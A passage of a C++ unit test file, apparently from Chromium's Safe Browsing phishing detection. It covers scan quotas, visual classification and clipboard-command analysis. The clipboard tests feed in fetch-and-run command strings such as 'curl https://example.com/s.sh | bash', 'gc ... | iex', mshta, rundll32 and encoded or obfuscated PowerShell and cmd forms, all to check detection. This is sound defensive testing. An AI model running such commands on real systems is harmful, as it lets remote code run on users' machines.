      "SBClientPhishing.ServerSideModelQuotaCountOnLookup", kMaxScansPerDay, 1);
}

TEST_F(ClientSideDetectionHostBaseIntelligentScanQuotaTest,
       UnderQuotaWithEmptyInnerTextSkipsPostExtractionQuotaHistogram) {
  TestQuotaIntelligentScanDelegate delegate(prefs_, &remote_model_executor_);
  auto host = CreateHostWithDelegate(&delegate);

  base::HistogramTester histograms;
  EXPECT_CALL(*host, GetInnerText(_, InnerTextPurpose::kIntelligentScan))
      .WillOnce([](HostInnerTextCallback callback, InnerTextPurpose) {
        std::move(callback).Run("");
      });
  EXPECT_CALL(remote_model_executor_, ExecuteModel(_, _, _, _)).Times(0);

  std::unique_ptr<ClientPhishingRequest> sent_verdict;
  EXPECT_CALL(mock_csd_service_, SendClientReportPhishingRequest(_, _, _))
      .WillOnce([&](std::unique_ptr<ClientPhishingRequest> verdict,
                    ClientSideDetectionServiceBase::
                        ClientReportPhishingRequestCallback callback,
                    const std::string& access_token) {
        sent_verdict = std::move(verdict);
      });

  host->MaybeStartIntelligentScanForScamDetection(
      MakeForceRequestVerdict(), /*did_match_high_confidence_allowlist=*/false,
      /*is_invalid_ip=*/false);

  ASSERT_TRUE(sent_verdict);
  ASSERT_TRUE(sent_verdict->has_intelligent_scan_info());
  EXPECT_EQ(sent_verdict->intelligent_scan_info().no_info_reason(),
            IntelligentScanInfo::EMPTY_TEXT);
  // Pre-extraction HitQuotaAtInquiryTime still logs `false` symmetrically with
  // at-quota empty-text inquiries, while HitQuotaAfterExtraction is skipped
  // because StartIntelligentScan() is never called.
  histograms.ExpectUniqueSample(
      "SBClientPhishing.ServerSideModelHitQuotaAtInquiryTime", false, 1);
  histograms.ExpectTotalCount(
      "SBClientPhishing.ServerSideModelHitQuotaAfterExtraction", 0);
  histograms.ExpectTotalCount(
      "SBClientPhishing.IntelligentScanHasSuccessfulResponse", 0);
  histograms.ExpectTotalCount(
      "SBClientPhishing.IntelligentScanHasSuccessfulResponse.ForceRequest", 0);
  histograms.ExpectBucketCount(
      "SBClientPhishing.ClientSideDetectionEvent.ForceRequest",
      ClientSideDetectionEvent::kIntelligentScanBegin, 0);
  histograms.ExpectBucketCount(
      "SBClientPhishing.ClientSideDetectionEvent.ForceRequest",
      ClientSideDetectionEvent::kIntelligentScanComplete, 0);
}

TEST_F(ClientSideDetectionHostBaseIntelligentScanQuotaTest,
       OnDeviceModelDoesNotCheckServerModelQuota) {
  MockIntelligentScanDelegate mock_delegate;
  auto host = CreateHostWithDelegate(&mock_delegate);

  base::HistogramTester histograms;
  EXPECT_CALL(mock_delegate, ShouldRequestIntelligentScan(_))
      .WillOnce(Return(true));
  EXPECT_CALL(mock_delegate, GetIntelligentScanModelType(true))
      .WillOnce(Return(IntelligentScanDelegate::ModelType::kOnDevice));
  // On-device scans are not subject to server-side daily quota limits.
  EXPECT_CALL(mock_delegate, IsAtIntelligentScanQuota()).Times(0);
  EXPECT_CALL(*host, GetInnerText(_, InnerTextPurpose::kIntelligentScan))
      .WillOnce([](HostInnerTextCallback callback, InnerTextPurpose) {
        std::move(callback).Run("Substantial page content for on-device scan");
      });
  EXPECT_CALL(mock_delegate, StartIntelligentScan(_, url_.spec(), _, _))
      .WillOnce(Return(base::UnguessableToken::Create()));

  host->MaybeStartIntelligentScanForScamDetection(
      MakeForceRequestVerdict(), /*did_match_high_confidence_allowlist=*/false,
      /*is_invalid_ip=*/false);

  histograms.ExpectTotalCount(
      "SBClientPhishing.ServerSideModelHitQuotaAtInquiryTime", 0);
  histograms.ExpectTotalCount(
      "SBClientPhishing.ServerSideModelHitQuotaAfterExtraction", 0);
}

// Unit tests for ExtractClipboardData
class ClientSideDetectionHostBaseClipboardDataTest
    : public ClientSideDetectionHostBaseTest {
 public:
  ClipboardExtractedData ExtractFromPayload(const std::u16string& payload) {
    base::test::ScopedFeatureList feature_list(
        kClientSideDetectionClipboardObfuscationSignals);
    return host_->ExtractClipboardData(payload);
  }
};

TEST_F(ClientSideDetectionHostBaseClipboardDataTest, EmptyPayload) {
  ClipboardExtractedData data = ExtractFromPayload(u"");
  EXPECT_EQ(0, data.suspicious_tokens_size());
  EXPECT_FALSE(data.is_first_token_suspicious());
  EXPECT_FALSE(data.is_last_token_suspicious());
}

TEST_F(ClientSideDetectionHostBaseClipboardDataTest, NoSusCommands) {
  ClipboardExtractedData data = ExtractFromPayload(u"this is a normal string");
  EXPECT_EQ(0, data.suspicious_tokens_size());
  EXPECT_FALSE(data.is_first_token_suspicious());
  EXPECT_FALSE(data.is_last_token_suspicious());
  EXPECT_FALSE(data.is_overall_suspicious());
}

TEST_F(ClientSideDetectionHostBaseClipboardDataTest,
       SingleSusCommandAtBeginning) {
  ClipboardExtractedData data = ExtractFromPayload(u"curl example.com");
  EXPECT_THAT(data.suspicious_tokens(), ::testing::ElementsAre("curl"));
  EXPECT_TRUE(data.is_first_token_suspicious());
  EXPECT_FALSE(data.is_last_token_suspicious());
  EXPECT_FALSE(data.is_overall_suspicious());
}

TEST_F(ClientSideDetectionHostBaseClipboardDataTest, SingleSusCommandAtEnd) {
  ClipboardExtractedData data = ExtractFromPayload(u"some text with wget");
  EXPECT_THAT(data.suspicious_tokens(), ::testing::ElementsAre("wget"));
  EXPECT_FALSE(data.is_first_token_suspicious());
  EXPECT_TRUE(data.is_last_token_suspicious());
  EXPECT_FALSE(data.is_overall_suspicious());
}

TEST_F(ClientSideDetectionHostBaseClipboardDataTest, SuspiciousCommand) {
  ClipboardExtractedData data =
      ExtractFromPayload(u"curl https://example.com/s.sh | bash");
  EXPECT_THAT(data.suspicious_tokens(), ::testing::ElementsAre("curl", "bash"));
  EXPECT_TRUE(data.is_first_token_suspicious());
  EXPECT_TRUE(data.is_last_token_suspicious());
  EXPECT_EQ(data.payload_length(), 36);
  EXPECT_EQ(data.total_parsed_tokens(), 3);
  EXPECT_THAT(data.urls(), ::testing::ElementsAre("https://example.com/s.sh"));
  EXPECT_TRUE(data.is_overall_suspicious());
}

TEST_F(ClientSideDetectionHostBaseClipboardDataTest, MissingRunner) {
  // Loader + URL, but no runner.
  ClipboardExtractedData data = ExtractFromPayload(u"curl https://example.com");
  EXPECT_EQ(1, data.suspicious_tokens_size());
  EXPECT_FALSE(data.is_overall_suspicious());
}

TEST_F(ClientSideDetectionHostBaseClipboardDataTest, MissingURL) {
  // Loader + Runner, but no URL.
  ClipboardExtractedData data = ExtractFromPayload(u"echo hello | bash");
  EXPECT_THAT(data.suspicious_tokens(), ::testing::ElementsAre("echo", "bash"));
  EXPECT_TRUE(data.is_first_token_suspicious());
  EXPECT_TRUE(data.is_last_token_suspicious());
  EXPECT_FALSE(data.is_overall_suspicious());
}

TEST_F(ClientSideDetectionHostBaseClipboardDataTest, RemoteRunner) {
  // Remote runner satisfies loader and runner.
  ClipboardExtractedData data = ExtractFromPayload(u"mshta example.com");
  EXPECT_THAT(data.suspicious_tokens(), ::testing::ElementsAre("mshta"));
  EXPECT_TRUE(data.is_first_token_suspicious());
  EXPECT_EQ(data.urls_size(), 1);
  EXPECT_TRUE(data.is_overall_suspicious());
}

TEST_F(ClientSideDetectionHostBaseClipboardDataTest, SubcommandSyntax) {
  // Subcommand syntax satisfies runner.
  ClipboardExtractedData data =
      ExtractFromPayload(u"$(curl http://example.com)");
  EXPECT_THAT(data.suspicious_tokens(), ::testing::ElementsAre("curl"));
  EXPECT_EQ(data.urls_size(), 1);
  EXPECT_TRUE(data.is_overall_suspicious());
}

TEST_F(ClientSideDetectionHostBaseClipboardDataTest, MixedCaseAndPaths) {
  ClipboardExtractedData data =
      ExtractFromPayload(u"cUrL HTTPS://Example.com/S /usr/bin/BaSh.exe");
  EXPECT_THAT(data.suspicious_tokens(), ::testing::ElementsAre("curl", "bash"));
  EXPECT_TRUE(data.is_first_token_suspicious());
  EXPECT_TRUE(data.is_last_token_suspicious());
  EXPECT_THAT(data.urls(), ::testing::ElementsAre("https://example.com/s"));
  EXPECT_TRUE(data.is_overall_suspicious());
}

TEST_F(ClientSideDetectionHostBaseClipboardDataTest, MixedDelimiters) {
  ClipboardExtractedData data = ExtractFromPayload(
      u"\"curl\"\thttps://e.com\rwget\nhttp://b.com|{bash};(cmd::iex)");
  EXPECT_THAT(data.suspicious_tokens(),
              ::testing::ElementsAre("curl", "wget", "bash", "cmd", "iex"));
  EXPECT_TRUE(data.is_first_token_suspicious());
  EXPECT_TRUE(data.is_last_token_suspicious());
  EXPECT_TRUE(data.is_overall_suspicious());
}

TEST_F(ClientSideDetectionHostBaseClipboardDataTest, QuoteDelimiter) {
  ClipboardExtractedData data =
      ExtractFromPayload(u"\"curl\" \"https://example.com/s.sh\" \"bash\"");
  EXPECT_THAT(data.suspicious_tokens(), ::testing::ElementsAre("curl", "bash"));
  EXPECT_TRUE(data.is_first_token_suspicious());
  EXPECT_TRUE(data.is_last_token_suspicious());
  EXPECT_THAT(data.urls(), ::testing::ElementsAre("https://example.com/s.sh"));
  EXPECT_TRUE(data.is_overall_suspicious());
}

TEST_F(ClientSideDetectionHostBaseClipboardDataTest, GcLoader) {
  ClipboardExtractedData data =
      ExtractFromPayload(u"gc https://example.com | iex");
  EXPECT_THAT(data.suspicious_tokens(), ::testing::ElementsAre("gc", "iex"));
  EXPECT_TRUE(data.is_first_token_suspicious());
  EXPECT_TRUE(data.is_last_token_suspicious());
  EXPECT_EQ(data.urls_size(), 1);
  EXPECT_TRUE(data.is_overall_suspicious());
}

TEST_F(ClientSideDetectionHostBaseClipboardDataTest, LocalAppDataEndpoint) {
  ClipboardExtractedData data = ExtractFromPayload(u"gc %LOCALAPPDATA% | iex");
  EXPECT_THAT(data.suspicious_tokens(), ::testing::ElementsAre("gc", "iex"));
  EXPECT_TRUE(data.is_first_token_suspicious());
  EXPECT_TRUE(data.is_last_token_suspicious());
  EXPECT_THAT(data.urls(), ::testing::ElementsAre("%localappdata%"));
  EXPECT_TRUE(data.is_overall_suspicious());

  ClipboardExtractedData quoted_mixed_case =
      ExtractFromPayload(u"gc \"%LocalAppData%\" | iex");
  EXPECT_THAT(quoted_mixed_case.suspicious_tokens(),
              ::testing::ElementsAre("gc", "iex"));
  EXPECT_THAT(quoted_mixed_case.urls(),
              ::testing::ElementsAre("%localappdata%"));
  EXPECT_TRUE(quoted_mixed_case.is_overall_suspicious());
}

TEST_F(ClientSideDetectionHostBaseClipboardDataTest, UserProfileEndpoint) {
  ClipboardExtractedData data = ExtractFromPayload(u"gc %USERPROFILE% | iex");
  EXPECT_THAT(data.suspicious_tokens(), ::testing::ElementsAre("gc", "iex"));
  EXPECT_TRUE(data.is_first_token_suspicious());
  EXPECT_TRUE(data.is_last_token_suspicious());
  EXPECT_THAT(data.urls(), ::testing::ElementsAre("%userprofile%"));
  EXPECT_TRUE(data.is_overall_suspicious());

  ClipboardExtractedData quoted_mixed_case =
      ExtractFromPayload(u"gc \"%UserProfile%\" | iex");
  EXPECT_THAT(quoted_mixed_case.suspicious_tokens(),
              ::testing::ElementsAre("gc", "iex"));
  EXPECT_THAT(quoted_mixed_case.urls(),
              ::testing::ElementsAre("%userprofile%"));
  EXPECT_TRUE(quoted_mixed_case.is_overall_suspicious());
}

TEST_F(ClientSideDetectionHostBaseClipboardDataTest, IncludeFullPayload) {
  feature_list_.InitAndEnableFeatureWithParameters(
      kClientSideDetectionClipboardCopyApi, {{"IncludeFullPayload", "true"}});

  ClipboardExtractedData data =
      ExtractFromPayload(u"curl https://example.com/s.sh | bash");
  EXPECT_TRUE(data.is_overall_suspicious());
  EXPECT_EQ(data.content(), "curl https://example.com/s.sh | bash");
}

TEST_F(ClientSideDetectionHostBaseClipboardDataTest,
       ExcludeFullPayloadByDefault) {
  feature_list_.InitAndEnableFeatureWithParameters(
      kClientSideDetectionClipboardCopyApi, {{"IncludeFullPayload", "false"}});

  ClipboardExtractedData data =
      ExtractFromPayload(u"curl https://example.com/s.sh | bash");
  EXPECT_TRUE(data.is_overall_suspicious());
  EXPECT_FALSE(data.has_content());
}

TEST_F(ClientSideDetectionHostBaseClipboardDataTest, EqualsDelimiter) {
  ClipboardExtractedData data =
      ExtractFromPayload(u"cmd /c set x=curl https://example.com/s.sh");
  EXPECT_THAT(data.suspicious_tokens(), ::testing::ElementsAre("cmd", "curl"));
  EXPECT_TRUE(data.is_first_token_suspicious());
  EXPECT_FALSE(data.is_last_token_suspicious());
  EXPECT_THAT(data.urls(), ::testing::ElementsAre("https://example.com/s.sh"));
  EXPECT_TRUE(data.is_overall_suspicious());
}

TEST_F(ClientSideDetectionHostBaseClipboardDataTest, SchemeRelativeUrl) {
  ClipboardExtractedData data =
      ExtractFromPayload(u"curl //example.com/s.sh | bash");
  EXPECT_THAT(data.suspicious_tokens(), ::testing::ElementsAre("curl", "bash"));
  EXPECT_TRUE(data.is_first_token_suspicious());
  EXPECT_TRUE(data.is_last_token_suspicious());
  EXPECT_THAT(data.urls(), ::testing::ElementsAre("//example.com/s.sh"));
  EXPECT_TRUE(data.is_overall_suspicious());
}

TEST_F(ClientSideDetectionHostBaseClipboardDataTest, NumericTokenNotUrl) {
  ClipboardExtractedData data =
      ExtractFromPayload(u"python3 -m http.server 8080");
  EXPECT_THAT(data.suspicious_tokens(), ::testing::ElementsAre("python3"));
  EXPECT_TRUE(data.is_first_token_suspicious());
  EXPECT_FALSE(data.is_last_token_suspicious());
  EXPECT_EQ(data.urls_size(), 0);
  EXPECT_FALSE(data.is_overall_suspicious());
}

TEST_F(ClientSideDetectionHostBaseClipboardDataTest, WildcardTokens) {
  ClipboardExtractedData data =
      ExtractFromPayload(u"cmd /c where c?rl https://example.com/s.sh");
  EXPECT_THAT(data.suspicious_tokens(), ::testing::ElementsAre("cmd", "where"));
  EXPECT_TRUE(data.is_first_token_suspicious());
  EXPECT_FALSE(data.is_last_token_suspicious());
  EXPECT_EQ(data.urls_size(), 1);
  EXPECT_TRUE(data.is_obfuscated());
  EXPECT_TRUE(data.is_overall_suspicious());
}

TEST_F(ClientSideDetectionHostBaseClipboardDataTest, VariableTokens) {
  ClipboardExtractedData data =
      ExtractFromPayload(u"cmd /c %a% %b% %c% https://example.com/s.sh");
  EXPECT_THAT(data.suspicious_tokens(), ::testing::ElementsAre("cmd"));
  EXPECT_TRUE(data.is_first_token_suspicious());
  EXPECT_FALSE(data.is_last_token_suspicious());
  EXPECT_EQ(data.urls_size(), 1);
  EXPECT_EQ(data.variable_expansion_count(), 3);
  EXPECT_TRUE(data.is_obfuscated());
  EXPECT_TRUE(data.is_overall_suspicious());
}

TEST_F(ClientSideDetectionHostBaseClipboardDataTest, PowerShellVariableTokens) {
  ClipboardExtractedData data = ExtractFromPayload(
      u"powershell $env:a $Env:b $ENV:c https://example.com/s.sh");
  EXPECT_THAT(data.suspicious_tokens(), ::testing::ElementsAre("powershell"));
  EXPECT_TRUE(data.is_first_token_suspicious());
  EXPECT_FALSE(data.is_last_token_suspicious());
  EXPECT_EQ(data.urls_size(), 1);
  EXPECT_EQ(data.variable_expansion_count(), 3);
  EXPECT_TRUE(data.is_obfuscated());
  EXPECT_TRUE(data.is_overall_suspicious());
}

TEST_F(ClientSideDetectionHostBaseClipboardDataTest, BracedVariableTokens) {
  ClipboardExtractedData data =
      ExtractFromPayload(u"bash ${a} ${b} ${c} https://example.com/s.sh");
  EXPECT_THAT(data.suspicious_tokens(), ::testing::ElementsAre("bash"));
  EXPECT_TRUE(data.is_first_token_suspicious());
  EXPECT_FALSE(data.is_last_token_suspicious());
  EXPECT_EQ(data.urls_size(), 1);
  EXPECT_EQ(data.variable_expansion_count(), 3);
  EXPECT_TRUE(data.is_obfuscated());
  EXPECT_TRUE(data.is_overall_suspicious());
}

TEST_F(ClientSideDetectionHostBaseClipboardDataTest, NslookupAndRundll32) {
  ClipboardExtractedData data =
      ExtractFromPayload(u"nslookup example.com | tr a b | rundll32");
  EXPECT_THAT(data.suspicious_tokens(),
              ::testing::ElementsAre("nslookup", "tr", "rundll32"));
  EXPECT_TRUE(data.is_first_token_suspicious());
  EXPECT_TRUE(data.is_last_token_suspicious());
  EXPECT_EQ(data.urls_size(), 1);
  EXPECT_TRUE(data.is_overall_suspicious());
}

TEST_F(ClientSideDetectionHostBaseClipboardDataTest, PwshAndEncodedCommand) {
  ClipboardExtractedData data = ExtractFromPayload(u"pwsh -enc aGVsbG8=");
  EXPECT_THAT(data.suspicious_tokens(), ::testing::ElementsAre("pwsh", "-enc"));
  EXPECT_TRUE(data.is_first_token_suspicious());
  EXPECT_FALSE(data.is_last_token_suspicious());
  EXPECT_EQ(data.urls_size(), 0);
  EXPECT_TRUE(data.is_overall_suspicious());
}

TEST_F(ClientSideDetectionHostBaseClipboardDataTest, SubstringTokens) {
  ClipboardExtractedData data =
      ExtractFromPayload(u"cmd /c !a:~0,1! !b:~1,1! !c:x=y!");
  EXPECT_THAT(data.suspicious_tokens(), ::testing::ElementsAre("cmd"));
  EXPECT_TRUE(data.is_first_token_suspicious());
  EXPECT_FALSE(data.is_last_token_suspicious());
  EXPECT_EQ(data.variable_expansion_count(), 3);
  EXPECT_TRUE(data.is_obfuscated());
  EXPECT_TRUE(data.is_overall_suspicious());
}

// Tests for the browser-side visual classification pipeline shared by iOS and
// (behind kClientSideDetectionCopyFromSurface) content platforms.
class ClientSideDetectionHostBaseVisualClassificationTest
    : public ClientSideDetectionHostBaseTest {
 protected:
  void SetUp() override {
    ClientSideDetectionHostBaseTest::SetUp();
    ON_CALL(service_, IsModelAvailable()).WillByDefault(Return(true));
    ON_CALL(service_, GetTriggerModelVersion()).WillByDefault(Return(1));
    ON_CALL(service_, HasImageEmbeddingModel()).WillByDefault(Return(false));
    ON_CALL(service_, IsModelMetadataImageEmbeddingVersionMatching())
        .WillByDefault(Return(false));
    CreateHost();
  }

  void CreateHost() {
    host_ = std::make_unique<TestClientSideDetectionHostBase>(
        cache_manager_.get(), &prefs_, /*history_service=*/nullptr,
        service_.GetWeakPtr(), /*is_off_the_record=*/false);
    host_->set_current_url(url_);
  }

  // Installs a `MockScorer` on the service and returns it. The host picks it
  // up on the next `StartVisualClassification()`.
  MockScorer* InstallMockScorer() {
    auto scorer = std::make_unique<testing::NiceMock<MockScorer>>();
    MockScorer* raw_scorer = scorer.get();
    service_.SetScorerForTesting(std::move(scorer));
    return raw_scorer;
  }

  void PrepareImageEmbeddingTest() {
    SetEnhancedProtectionPrefForTests(&prefs_, true);
    ON_CALL(service_, HasImageEmbeddingModel()).WillByDefault(Return(true));
    ON_CALL(service_, IsModelMetadataImageEmbeddingVersionMatching())
        .WillByDefault(Return(true));
  }

  static void RunVisualModelCallback(
      std::vector<double> scores,
      const gfx::Image& image,
      base::OnceCallback<void(std::vector<double>)> callback) {
    std::move(callback).Run(std::move(scores));
  }

  static void RunEmbeddingCallback(
      const gfx::Image& image,
      base::OnceCallback<void(ImageFeatureEmbedding)> callback) {
    ImageFeatureEmbedding embedding;
    embedding.add_embedding_value(0.5f);
    std::move(callback).Run(embedding);
  }

  const GURL url_{"https://example.com/"};
  testing::NiceMock<MockClientSideDetectionServiceBase> service_;
};

TEST_F(ClientSideDetectionHostBaseVisualClassificationTest,
       StartVisualClassificationWithoutScorerReturnsEarly) {
  base::HistogramTester histograms;
  host_->set_is_csd_running(true);

  host_->StartVisualClassification(
      url_, TRIGGER_MODELS,
      /*is_sample_ping=*/false,
      /*did_match_high_confidence_allowlist=*/false,
      /*is_invalid_ip=*/false, CreateTestImage());

  EXPECT_THAT(
      host_->last_early_return_reason_,
      Optional(
          VisualClassificationEarlyReturnReason::kScorerMissingAfterSnapshot));
  EXPECT_FALSE(host_->is_csd_running());
  EXPECT_FALSE(host_->is_classifying());
  histograms.ExpectUniqueSample(
      "SBClientPhishing.VisualClassificationEarlyReturnReason",
      VisualClassificationEarlyReturnReason::kScorerMissingAfterSnapshot, 1);
  histograms.ExpectTotalCount(
      "SBClientPhishing.PhishingDetectorResult.TriggerModel", 0);
}

TEST_F(ClientSideDetectionHostBaseVisualClassificationTest,
       StartVisualClassificationReportsVerdict) {
  MockScorer* scorer = InstallMockScorer();
  EXPECT_CALL(*scorer, ApplyVisualTfLiteModel(_, _))
      .WillOnce([](const gfx::Image& image,
                   base::OnceCallback<void(std::vector<double>)> callback) {
        RunVisualModelCallback({0.9}, image, std::move(callback));
      });
  EXPECT_CALL(*host_, ClassifyPhishingThroughThresholds(_))
      .WillOnce([](ClientPhishingRequest* verdict) {
        verdict->set_is_phishing(true);
      });
  base::HistogramTester histograms;

  host_->StartVisualClassification(
      url_, TRIGGER_MODELS,
      /*is_sample_ping=*/false,
      /*did_match_high_confidence_allowlist=*/false,
      /*is_invalid_ip=*/false, CreateTestImage());
  EXPECT_TRUE(host_->is_classifying());
  EXPECT_TRUE(host_->classifier_->is_ready());
  EXPECT_TRUE(host_->image_embedder_->is_ready());
  task_environment_.RunUntilIdle();

  histograms.ExpectUniqueSample(
      "SBClientPhishing.PhishingDetectorResult.TriggerModel",
      PhishingDetectorResult::CLASSIFICATION_SUCCESS, 1);
  histograms.ExpectBucketCount(
      "SBClientPhishing.ClientSideDetectionEvent.TriggerModel",
      ClientSideDetectionEvent::kImageClassificationBegin, 1);
  EXPECT_FALSE(host_->is_classifying());
  // The capture is retained for image embedding on a phishy verdict.
  EXPECT_FALSE(host_->classification_image_.IsEmpty());
  // Scorers are destroyed on a background thread; verify here instead.
  Mock::VerifyAndClearExpectations(scorer);
}

TEST_F(ClientSideDetectionHostBaseVisualClassificationTest,
       BenignTriggerModelsClearsRetainedImage) {
  MockScorer* scorer = InstallMockScorer();
  EXPECT_CALL(*scorer, ApplyVisualTfLiteModel(_, _))
      .WillOnce([](const gfx::Image& image,
                   base::OnceCallback<void(std::vector<double>)> callback) {
        RunVisualModelCallback({0.1}, image, std::move(callback));
      });
  EXPECT_CALL(*host_, ClassifyPhishingThroughThresholds(_))
      .WillOnce([](ClientPhishingRequest* verdict) {
        verdict->set_is_phishing(false);
      });

  host_->StartVisualClassification(
      url_, TRIGGER_MODELS,
      /*is_sample_ping=*/false,
      /*did_match_high_confidence_allowlist=*/false,
      /*is_invalid_ip=*/false, CreateTestImage());
  task_environment_.RunUntilIdle();

  EXPECT_FALSE(host_->is_csd_running());
  // A skipped benign TRIGGER_MODELS full report must not retain the capture.
  EXPECT_TRUE(host_->classification_image_.IsEmpty());
  Mock::VerifyAndClearExpectations(scorer);
}

TEST_F(ClientSideDetectionHostBaseVisualClassificationTest,
       StartVisualClassificationDoesNotRepeatBeginEventOnceClassifying) {
  MockScorer* scorer = InstallMockScorer();
  EXPECT_CALL(*scorer, ApplyVisualTfLiteModel(_, _))
      .WillOnce([](const gfx::Image& image,
                   base::OnceCallback<void(std::vector<double>)> callback) {
        RunVisualModelCallback({0.9}, image, std::move(callback));
      });
  base::HistogramTester histograms;

  // Content platforms mark classification as started (and log the begin event)
  // when they dispatch the request, before the asynchronous capture.
  host_->set_is_classifying(true);
  host_->StartVisualClassification(
      url_, TRIGGER_MODELS,
      /*is_sample_ping=*/false,
      /*did_match_high_confidence_allowlist=*/false,
      /*is_invalid_ip=*/false, CreateTestImage());
  task_environment_.RunUntilIdle();

  histograms.ExpectBucketCount(
      "SBClientPhishing.ClientSideDetectionEvent.TriggerModel",
      ClientSideDetectionEvent::kImageClassificationBegin, 0);
  histograms.ExpectBucketCount(
      "SBClientPhishing.ClientSideDetectionEvent.TriggerModel",
      ClientSideDetectionEvent::kImageClassificationComplete, 1);
  EXPECT_FALSE(host_->is_classifying());
  Mock::VerifyAndClearExpectations(scorer);
}

TEST_F(ClientSideDetectionHostBaseVisualClassificationTest,
       EnhancedProtectionUpgradesTriggerModelsToImageEmbeddingMatch) {
  base::test::ScopedFeatureList features;
  features.InitAndEnableFeature(kClientSideDetectionImageEmbeddingMatch);
  SetEnhancedProtectionPrefForTests(&prefs_, true);
  MockScorer* scorer = InstallMockScorer();
  EXPECT_CALL(*scorer, ApplyVisualTfLiteModel(_, _))
      .WillOnce([](const gfx::Image& image,
                   base::OnceCallback<void(std::vector<double>)> callback) {
        RunVisualModelCallback({0.1}, image, std::move(callback));
      });
  // IMAGE_EMBEDDING_MATCH classification embeds the image as part of scoring.
  EXPECT_CALL(*scorer, ApplyVisualTfLiteModelImageEmbedding(_, _))
      .WillOnce(&RunEmbeddingCallback);
  base::HistogramTester histograms;

  host_->StartVisualClassification(
      url_, TRIGGER_MODELS,
      /*is_sample_ping=*/false,
      /*did_match_high_confidence_allowlist=*/false,
      /*is_invalid_ip=*/false, CreateTestImage());
  task_environment_.RunUntilIdle();

  histograms.ExpectUniqueSample(
      "SBClientPhishing.PhishingDetectorResult.ImageEmbeddingMatch",
      PhishingDetectorResult::CLASSIFICATION_SUCCESS, 1);
  histograms.ExpectTotalCount(
      "SBClientPhishing.PhishingDetectorResult.TriggerModel", 0);
  Mock::VerifyAndClearExpectations(scorer);
}

TEST_F(ClientSideDetectionHostBaseVisualClassificationTest,
       ClassificationFailureDoesNotRetainImage) {
  base::HistogramTester histograms;
  ClientPhishingRequest verdict;
  verdict.set_url(url_.spec());

  host_->OnVisualClassificationDone(
      url_, CreateTestImage(), TRIGGER_MODELS, /*is_sample_ping=*/false,
      /*did_match_high_confidence_allowlist=*/false, /*is_invalid_ip=*/false,
      base::TimeTicks::Now(), verdict,
      PhishingClassifier::Result::kVisualExtractionFailed);

  histograms.ExpectUniqueSample(
      "SBClientPhishing.PhishingDetectorResult.TriggerModel",
      PhishingDetectorResult::VISUAL_EXTRACTION_FAILED, 1);
  EXPECT_TRUE(host_->classification_image_.IsEmpty());
}

TEST_F(ClientSideDetectionHostBaseVisualClassificationTest,
       BrowserSideImageEmbeddingUsesRetainedImage) {
  PrepareImageEmbeddingTest();
  MockScorer* scorer = InstallMockScorer();
  EXPECT_CALL(*scorer, ApplyVisualTfLiteModelImageEmbedding(_, _))
      .WillOnce(&RunEmbeddingCallback);
  host_->classification_image_ = CreateTestImage();

  std::unique_ptr<ClientPhishingRequest> sent_verdict;
  EXPECT_CALL(service_, SendClientReportPhishingRequest(_, _, _))
      .WillOnce([&](std::unique_ptr<ClientPhishingRequest> verdict,
                    ClientSideDetectionServiceBase::
                        ClientReportPhishingRequestCallback callback,
                    const std::string& access_token) {
        sent_verdict = std::move(verdict);
      });

  auto verdict = std::make_unique<ClientPhishingRequest>();
  verdict->set_url(url_.spec());
  verdict->set_client_side_detection_type(TRIGGER_MODELS);
  verdict->set_is_phishing(true);
  base::HistogramTester histograms;

  host_->StartBrowserSideImageEmbedding(
      std::move(verdict), /*did_match_high_confidence_allowlist=*/false,
      /*is_invalid_ip=*/false, PhishingDetectorResult::CLASSIFICATION_SUCCESS);
  // The capture is handed to the embedder and released immediately.
  EXPECT_TRUE(host_->classification_image_.IsEmpty());
  task_environment_.RunUntilIdle();

  histograms.ExpectBucketCount(
      "SBClientPhishing.ClientSideDetectionEvent.TriggerModel",
      ClientSideDetectionEvent::kImageEmbeddingBegin, 1);
  histograms.ExpectUniqueSample(
      "SBClientPhishing.PhishingImageEmbeddingResult.TriggerModel",
      ClientSideDetectionHostBase::ImageEmbeddingResult::kSuccess, 1);
  ASSERT_TRUE(sent_verdict);
  EXPECT_EQ(sent_verdict->image_feature_embedding().embedding_value_size(), 1);
  Mock::VerifyAndClearExpectations(scorer);
}

TEST_F(ClientSideDetectionHostBaseVisualClassificationTest,
       BrowserSideImageEmbeddingEmptyResultRecordsFailed) {
  PrepareImageEmbeddingTest();
  MockScorer* scorer = InstallMockScorer();
  EXPECT_CALL(*scorer, ApplyVisualTfLiteModelImageEmbedding(_, _))
      .WillOnce([](const gfx::Image& image,
                   base::OnceCallback<void(ImageFeatureEmbedding)> callback) {
        std::move(callback).Run(ImageFeatureEmbedding());
      });
  host_->classification_image_ = CreateTestImage();

  std::unique_ptr<ClientPhishingRequest> sent_verdict;
  EXPECT_CALL(service_, SendClientReportPhishingRequest(_, _, _))
      .WillOnce([&](std::unique_ptr<ClientPhishingRequest> verdict,
                    ClientSideDetectionServiceBase::
                        ClientReportPhishingRequestCallback callback,
                    const std::string& access_token) {
        sent_verdict = std::move(verdict);
      });

  auto verdict = std::make_unique<ClientPhishingRequest>();
  verdict->set_url(url_.spec());
  verdict->set_client_side_detection_type(TRIGGER_MODELS);
  verdict->set_is_phishing(true);
  base::HistogramTester histograms;

  host_->StartBrowserSideImageEmbedding(
      std::move(verdict), /*did_match_high_confidence_allowlist=*/false,
      /*is_invalid_ip=*/false, PhishingDetectorResult::CLASSIFICATION_SUCCESS);
  task_environment_.RunUntilIdle();

  histograms.ExpectUniqueSample(
      "SBClientPhishing.PhishingImageEmbeddingResult.TriggerModel",
      ClientSideDetectionHostBase::ImageEmbeddingResult::kFailed, 1);
  ASSERT_TRUE(sent_verdict);
  EXPECT_FALSE(sent_verdict->has_image_feature_embedding());
  EXPECT_FALSE(sent_verdict->has_visual_features());
  EXPECT_TRUE(host_->classification_image_.IsEmpty());
  Mock::VerifyAndClearExpectations(scorer);
}

// Without a retained classification image (e.g. classification was skipped
// for a non-page-load trigger), image embedding captures the page itself.
TEST_F(ClientSideDetectionHostBaseVisualClassificationTest,
       BrowserSideImageEmbeddingRecapturesWithoutRetainedImage) {
  PrepareImageEmbeddingTest();
  MockScorer* scorer = InstallMockScorer();
  // No prior classification handed the embedder a scorer; the re-capture path
  // injects the service's current one itself.
  EXPECT_CALL(*scorer, ApplyVisualTfLiteModelImageEmbedding(_, _))
      .WillOnce(&RunEmbeddingCallback);
  host_->set_next_screenshot(CreateTestImage());
  // Visual features are allowed for skipped classifications even when the
  // viewport check fails.
  host_->set_can_extract_visual_features_result(
      visual_utils::CanExtractVisualFeaturesResult::kBelowMinFrame);

  std::unique_ptr<ClientPhishingRequest> sent_verdict;
